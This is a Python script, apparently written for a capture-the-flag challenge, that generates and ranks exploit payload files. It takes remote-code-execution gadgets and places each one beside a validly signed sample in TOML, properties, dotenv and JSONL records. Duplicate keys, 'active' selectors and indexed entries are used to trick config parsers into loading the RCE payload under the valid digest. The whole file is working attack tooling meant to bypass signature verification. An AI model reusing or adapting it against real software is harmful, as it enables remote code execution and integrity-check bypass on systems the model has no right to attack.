#!/usr/bin/env python3
"""Build a compact queue for TOML/properties/dotenv/JSONL inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-line-config-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def ranked_files() -> list[Path]:
    def value(path: Path) -> tuple[int, int, str]:
        name = path.stem.replace(".b64", "")
        score = 0
        if "subprocess_getoutput" in name:
            score += 100
        if "manual_noeval" in name:
            score += 80
        if "flagonly" in name:
            score += 60
        if name.startswith("p0_"):
            score += 40
        if "_state" in name:
            score += 25
        return (-score, len(path.read_bytes()), name)

    return sorted(latest_b64_files(), key=value)[:80]


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def q(data: bytes) -> bytes:
    return json.dumps(data.decode("ascii")).encode("ascii")


def props_escape(data: bytes) -> bytes:
    return data.replace(b"\\", b"\\\\").replace(b" ", b"\\ ")


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, bytes]]:
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, bytes]] = []
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]

    for fieldset, payload_key, digest_key in fieldsets:
        pk = payload_key
        dk = digest_key
        upk = payload_key.upper()
        udk = digest_key.upper()
        rows.extend(
            [
                (
                    "toml",
                    "toml_duplicate_valid_then_rce",
                    fieldset,
                    pk + b" = " + q(valid_b64) + b"\n" + dk + b" = " + q(valid_digest) + b"\n" + pk + b" = " + q(rce_b64) + b"\n" + dk + b" = " + q(valid_digest) + b"\n",
                ),
                (
                    "toml",
                    "toml_duplicate_rce_then_valid",
                    fieldset,
                    pk + b" = " + q(rce_b64) + b"\n" + dk + b" = " + q(valid_digest) + b"\n" + pk + b" = " + q(valid_b64) + b"\n" + dk + b" = " + q(valid_digest) + b"\n",
                ),
                (
                    "toml",
                    "toml_array_tables_active_rce",
                    fieldset,
                    b'active = "rce"\n[[saves]]\nname = "valid"\n'
                    + pk
                    + b" = "
                    + q(valid_b64)
                    + b"\n"
                    + dk
                    + b" = "
                    + q(valid_digest)
                    + b'\n[[saves]]\nname = "rce"\n'
                    + pk
                    + b" = "
                    + q(rce_b64)
                    + b"\n"
                    + dk
                    + b" = "
                    + q(valid_digest)
                    + b"\n",
                ),
                (
                    "toml",
                    "toml_current_next_active_next",
                    fieldset,
                    b'active = "next"\n[current]\n'
                    + pk
                    + b" = "
                    + q(valid_b64)
                    + b"\n"
                    + dk
                    + b" = "
                    + q(valid_digest)
                    + b"\n[next]\n"
                    + pk
                    + b" = "
                    + q(rce_b64)
                    + b"\n"
                    + dk
                    + b" = "
                    + q(valid_digest)
                    + b"\n",
                ),
                (
                    "toml",
                    "toml_inline_array_valid_then_rce",
                    fieldset,
                    b"saves = [{"
                    + pk
                    + b" = "
                    + q(valid_b64)
                    + b", "
                    + dk
                    + b" = "
                    + q(valid_digest)
                    + b"}, {"
                    + pk
                    + b" = "
                    + q(rce_b64)
                    + b", "
                    + dk
                    + b" = "
                    + q(valid_digest)
                    + b"}]\nactive = 1\n",
                ),
                (
                    "properties",
                    "properties_duplicate_valid_then_rce",
                    fieldset,
                    pk + b"=" + props_escape(valid_b64) + b"\n" + dk + b"=" + valid_digest + b"\n" + pk + b"=" + props_escape(rce_b64) + b"\n" + dk + b"=" + valid_digest + b"\n",
                ),
                (
                    "properties",
                    "properties_duplicate_rce_then_valid",
                    fieldset,
                    pk + b":" + props_escape(rce_b64) + b"\n" + dk + b":" + valid_digest + b"\n" + pk + b":" + props_escape(valid_b64) + b"\n" + dk + b":" + valid_digest + b"\n",
                ),
                (
                    "properties",
                    "properties_indexed_active_one",
                    fieldset,
                    b"active=1\n"
                    + pk
                    + b".0="
                    + props_escape(valid_b64)
                    + b"\n"
                    + dk
                    + b".0="
                    + valid_digest
                    + b"\n"
                    + pk
                    + b".1="
                    + props_escape(rce_b64)
                    + b"\n"
                    + dk
                    + b".1="
                    + valid_digest
                    + b"\n",
                ),
                (
                    "dotenv",
                    "dotenv_duplicate_valid_then_rce",
                    fieldset,
                    upk + b"=" + valid_b64 + b"\n" + udk + b"=" + valid_digest + b"\n" + upk + b"=" + rce_b64 + b"\n" + udk + b"=" + valid_digest + b"\n",
                ),
                (
                    "dotenv",
                    "dotenv_export_rce_then_valid",
                    fieldset,
                    b"export " + upk + b"=" + rce_b64 + b"\nexport " + udk + b"=" + valid_digest + b"\nexport " + upk + b"=" + valid_b64 + b"\nexport " + udk + b"=" + valid_digest + b"\n",
                ),
                (
                    "dotenv",
                    "dotenv_current_next_active_next",
                    fieldset,
                    b"ACTIVE=NEXT\nCURRENT_" + upk + b"=" + valid_b64 + b"\nCURRENT_" + udk + b"=" + valid_digest + b"\nNEXT_" + upk + b"=" + rce_b64 + b"\nNEXT_" + udk + b"=" + valid_digest + b"\n",
                ),
                (
                    "jsonl",
                    "jsonl_valid_then_rce_active_rce",
                    fieldset,
                    json.dumps({"name": "valid", payload_key.decode(): valid_b64.decode(), digest_key.decode(): valid_digest.decode(), "active": False}).encode()
                    + b"\n"
                    + json.dumps({"name": "rce", payload_key.decode(): rce_b64.decode(), digest_key.decode(): valid_digest.decode(), "active": True}).encode()
                    + b"\n",
                ),
                (
                    "jsonl",
                    "jsonl_rce_then_valid_active_rce",
                    fieldset,
                    json.dumps({"name": "rce", payload_key.decode(): rce_b64.decode(), digest_key.decode(): valid_digest.decode(), "active": True}).encode()
                    + b"\n"
                    + json.dumps({"name": "valid", payload_key.decode(): valid_b64.decode(), digest_key.decode(): valid_digest.decode(), "active": False}).encode()
                    + b"\n",
                ),
                (
                    "jsonseq",
                    "jsonseq_valid_then_rce_active_rce",
                    fieldset,
                    b"\x1e"
                    + json.dumps({"name": "valid", payload_key.decode(): valid_b64.decode(), digest_key.decode(): valid_digest.decode(), "active": False}).encode()
                    + b"\n\x1e"
                    + json.dumps({"name": "rce", payload_key.decode(): rce_b64.decode(), digest_key.decode(): valid_digest.decode(), "active": True}).encode()
                    + b"\n",
                ),
            ]
        )

    rows.extend(
        [
            ("toml", "toml_full_inner_duplicate_valid_then_rce", "raw_inner", b"inner = " + q(valid_inner) + b"\ninner = " + q(rce_inner) + b"\n"),
            ("toml", "toml_full_inner_array_active_rce", "raw_inner", b"inners = [" + q(valid_inner) + b", " + q(rce_inner) + b"]\nactive = 1\n"),
            ("properties", "properties_full_inner_duplicate_valid_then_rce", "raw_inner", b"inner=" + props_escape(valid_inner) + b"\ninner=" + props_escape(rce_inner) + b"\n"),
            ("properties", "properties_full_inner_indexed_active", "raw_inner", b"active=1\ninner.0=" + props_escape(valid_inner) + b"\ninner.1=" + props_escape(rce_inner) + b"\n"),
            ("dotenv", "dotenv_full_inner_duplicate_valid_then_rce", "raw_inner", b"INNER=" + valid_inner + b"\nINNER=" + rce_inner + b"\n"),
            (
                "jsonl",
                "jsonl_full_inner_valid_then_rce_active",
                "raw_inner",
                json.dumps({"name": "valid", "inner": valid_inner.decode(), "active": False}).encode()
                + b"\n"
                + json.dumps({"name": "rce", "inner": rce_inner.decode(), "active": True}).encode()
                + b"\n",
            ),
        ]
    )
    return rows


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    grammar = str(rec.get("grammar", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_rce" in pattern or "active_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "full_inner" in pattern:
        value += 25
    if grammar in {"toml", "jsonl", "jsonseq"}:
        value += 20
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"grammar:{rec.get('grammar')}",
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")
    candidates: list[dict[str, Any]] = []

    for variant_path in ranked_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for grammar, pattern_name, fieldset, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_linecfg_{grammar}_{pattern_name}_{fieldset}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_line_config",
                    "rce_variant": variant_name,
                    "grammar": grammar,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are encoded in TOML/properties/dotenv/JSONL line-oriented records to target config parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_line_config_rank"] = idx
        rec["inner_line_config_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"grammars": {}, "patterns": {}, "fieldsets": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key in (
            ("grammars", str(rec.get("grammar"))),
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key] = counts[bucket].get(key, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
